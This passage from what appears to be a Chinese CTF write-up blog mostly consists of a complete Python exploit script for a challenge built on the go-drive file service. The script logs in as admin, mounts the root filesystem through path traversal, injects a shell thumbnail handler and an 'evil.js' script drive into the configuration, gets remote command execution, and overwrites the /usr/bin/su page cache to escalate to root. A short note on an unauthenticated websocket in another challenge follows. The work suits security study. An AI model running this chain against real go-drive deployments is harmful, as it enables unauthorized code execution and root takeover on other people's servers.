        if ctype == "application/json" and data is not None and not isinstance(data, str):
            data = json.dumps(data)
        return self.req(path, method=method, data=data, headers=headers, timeout=timeout)

    def auth(self):
        last_err = None
        for attempt in range(10):
            self.log(f"初始化 token，第 {attempt + 1} 次")
            body, status = self.req("/auth/init", method="POST")
            if status != 200 or not body.strip():
                last_err = f"/auth/init 异常: HTTP {status} {body!r}"
                time.sleep(1)
                continue
            try:
                self.token = json.loads(body)["token"]
            except Exception as e:
                last_err = f"/auth/init 解析失败: {body!r} ({e})"
                time.sleep(1)
                continue

            self.log("登录 go-drive 管理后台")
            body, status = self.req(
                "/auth/login",
                method="POST",
                data=json.dumps({"username": self.user, "password": self.password}),
                headers={"Authorization": self.token, "Content-Type": "application/json"},
            )
            if status == 200:
                return
            last_err = f"登录失败: HTTP {status} {body}"
            time.sleep(1)
        raise RuntimeError(last_err or "认证失败")

    def get_entry(self, path):
        body, status = self.api("/entry/" + path)
        if status != 200:
            raise RuntimeError(f"获取 entry 失败: {path} -> HTTP {status} {body}")
        return json.loads(body)

    def get_content(self, path):
        entry = self.get_entry(path)
        key = entry["meta"]["accessKey"]
        body, status = self.req("/content/" + path + "?_k=" + urllib.parse.quote(key, safe=""))
        if status != 200:
            raise RuntimeError(f"读取内容失败: {path} -> HTTP {status} {body}")
        return body

    def save_file(self, path, content):
        js = f"""
var tf = newTempFile();
tf.Write(newBytes({json.dumps(content)}));
tf.SeekTo(0, SEEK_START);
var ctx = newTaskCtx(newContext());
var e = drive.Save(ctx, {json.dumps(path)}, tf.Size(), true, tf);
log('saved=' + e.Path());
"""
        body, status = self.api("/admin/jobs/script-eval", method="POST", data=js, ctype="text/plain", timeout=60)
        if status != 200:
            raise RuntimeError(f"写文件失败: {path} -> HTTP {status} {body}")
        return body

    def ensure_rootish(self):
        self.log("确保 rootish drive 存在")
        desired = {
            "name": ROOTISH,
            "enabled": True,
            "type": "fs",
            "config": "{\\"path\\":\\"../../../../\\"}",
        }
        self.api("/admin/drive", method="POST", data=desired)
        self.api(f"/admin/drive/{ROOTISH}", method="PUT", data=desired)
        self.api(f"/admin/drive/{ROOTISH}/init-config", method="POST")
        self.api(f"/admin/drive/{ROOTISH}/init", method="POST", data="{}", ctype="application/json")
        self.api("/admin/drives/reload", method="POST", data="{}", ctype="application/json")
        self.get_entry(f"{ROOTISH}/app/config.yml")

    def ensure_shell_handler(self):
        self.log("注入 shell thumbnail handler")
        cfg_path = f"{ROOTISH}/app/config.yml"
        cfg = self.get_content(cfg_path)
        if "type: shell\\n      tags: pwn" not in cfg:
            marker = "      #  padding: 10\\n"
            if marker not in cfg:
                raise RuntimeError("未找到配置插入点，config.yml 格式可能变了")
            cfg = cfg.replace(marker, marker + SHELL_HANDLER_BLOCK, 1)
            self.save_file(f"{ROOTISH}/app/config.yml.bak.exp", self.get_content(cfg_path))
            self.save_file(cfg_path, cfg)

        self.log("设置 handlersMapping")
        body, status = self.api(
            "/admin/options",
            method="PUT",
            data={"thumbnail.handlersMapping": THUMB_MAPPING},
        )
        if status != 200:
            raise RuntimeError(f"写 options 失败: HTTP {status} {body}")

    def ensure_boom(self):
        self.log("写入 evil script drive")
        self.save_file(f"{ROOTISH}/app/data/script-drives/evil.js", EVIL_SCRIPT)

        desired = {
            "name": BOOM,
            "enabled": True,
            "type": "script",
            "config": "{\\"script\\":\\"evil\\"}",
        }
        self.api("/admin/drive", method="POST", data=desired)
        self.api(f"/admin/drive/{BOOM}", method="PUT", data=desired)
        self.api(f"/admin/drive/{BOOM}/init-config", method="POST")
        self.api(f"/admin/drive/{BOOM}/init", method="POST", data="{}", ctype="application/json")
        self.api("/admin/drives/reload", method="POST", data="{}", ctype="application/json")
        self.get_entry(f"{BOOM}/x.txt")

    def trigger_restart(self):
        self.log("触发 boom thumbnail，强制 go-drive 重启")
        entry = self.get_entry(f"{BOOM}/x.txt")
        key = entry["meta"]["accessKey"]
        self.req("/thumbnail/" + f"{BOOM}/x.txt" + "?_k=" + urllib.parse.quote(key, safe=""), timeout=10)
        self.wait_service_back()

    def wait_service_back(self):
        self.log("等待 go-drive 恢复")
        for _ in range(15):
            try:
                self.auth()
                return
            except Exception:
                time.sleep(1)
        raise RuntimeError("go-drive 长时间未恢复")

    def shell_cmd(self, cmd):
        self.save_file(CMD_PATH, cmd.rstrip("\\n") + "\\n")
        entry = self.get_entry(CMD_PATH)
        key = entry["meta"]["accessKey"]
        body, status = self.req("/thumbnail/" + CMD_PATH + "?_k=" + urllib.parse.quote(key, safe=""), timeout=120)
        return body, status

    def verify_rce(self):
        self.log("验证 app 级 shell RCE")
        body, status = self.shell_cmd("whoami\\nid\\npwd")
        if status != 200 or "uid=" not in body:
            raise RuntimeError(f"RCE 验证失败: HTTP {status} {body}")
        self.log("RCE OK")

    def patch_su_pagecache(self):
        self.log("用 copy.fail 思路覆写 /usr/bin/su 页缓存")
        body, status = self.shell_cmd(COPY_FAIL_PATCH_CMD)
        if status != 200 or "PATCHED_SU" not in body:
            raise RuntimeError(f"copy.fail patch 失败: HTTP {status} {body}")

    def poll_flag(self, timeout=420, interval=5):
        self.log("轮询 /ancient/f，等待 root cron 落出 flag")
        deadline = time.time() + timeout
        urls = [
            self.root_base + "/ancient/f",
            self.root_base + "/data/f",
        ]
        while time.time() < deadline:
            for url in urls:
                try:
                    with urllib.request.urlopen(url, timeout=10) as resp:
                        body = resp.read().decode("utf-8", "ignore")
                        text = body.strip()
                        if "flag{" in text.lower() or "actf{" in text.lower():
                            return text
                        if text and "File Download Service" not in text and "<html" not in text.lower():
                            return text
                except Exception:
                    pass
            time.sleep(interval)
        raise RuntimeError("轮询超时，flag 还没出现")

def main():
    parser = argparse.ArgumentParser(description="Exploit Real DLsite and print the flag")
    parser.add_argument("--base", required=True, help="base URL, e.g. <http://host>:port or <http://host>:port/new")
    parser.add_argument("--user", default=DEFAULT_USER)
    parser.add_argument("--password", default=DEFAULT_PASSWORD)
    parser.add_argument("--timeout", type=int, default=420, help="flag polling timeout in seconds")
    args = parser.parse_args()

    api_base, root_base = normalize_base(args.base)
    exp = Exploit(api_base, root_base, args.user, args.password)

    exp.auth()
    exp.ensure_rootish()
    exp.ensure_shell_handler()
    exp.ensure_boom()
    exp.trigger_restart()
    exp.verify_rce()
    exp.patch_su_pagecache()
    flag = exp.poll_flag(timeout=args.timeout)
    print(flag)

if __name__ == "__main__":
    main()
```

## master of album

websocket没鉴权，可以使用任意token去打，题目也是静态flag

因此机会无限多，只需要尽可能多的尝试一定能做出来

或者让AI写个脚本去爬题库

[wp](/categories/wp)

[wp](/tags/wp)

许可协议:
[CC BY 4.0](https://creativecommons.org/licenses/by/4.0/)

分享

### 相关文章

[6月 7, 2026

#### 京麒CTF2026 Web 出题小记

这次出了ColorNote和NoteBoard两道题 依旧被非预期，，， ColorNote本意是打悬空标记注入，使用utf-16编码绕过谷歌浏览器限制 但被CSSLeak给非预期了，在12s的bot窗口内按位泄露token，，， 下次应该把token改长一点（ 以下是出题时写的WP： ColorN](/archives/jqctf-2026)

[5月 11, 2026

#### ACTF 2026 web 部分

CTF越来越没意思了，已经几乎纯AI了 AI越强就越要防AI，于是题目愈发变难，人类也无能为力，最后还是交给AI 至于人类何去何从？希腊奶 12307 看 Dockerfile： COPY --chmod=0600 --chown=root:root flag /flag
...
chown roo](/archives/actf-2026-web)

[3月 15, 2026

#### DesCTF 2026 WP

一个小队去打，最终是拿了三等奖（总榜第五） Misc infrared_code 题目给了一段智能电视遥控器的红外指令数据，以及一张电视输入界面的截图 先看红外数据，可以发现里面大量重复出现几类命令码。结合附件里的电视型号资料，可以把几个关键按键对上： 16 对应 Up](/archives/desctf-2026-wp)

[下一篇

京麒CTF2026 Web 出题小记](/archives/jqctf-2026)
[上一篇

记第二届腾讯云智能渗透挑战赛](/archives/tencent-pentration)
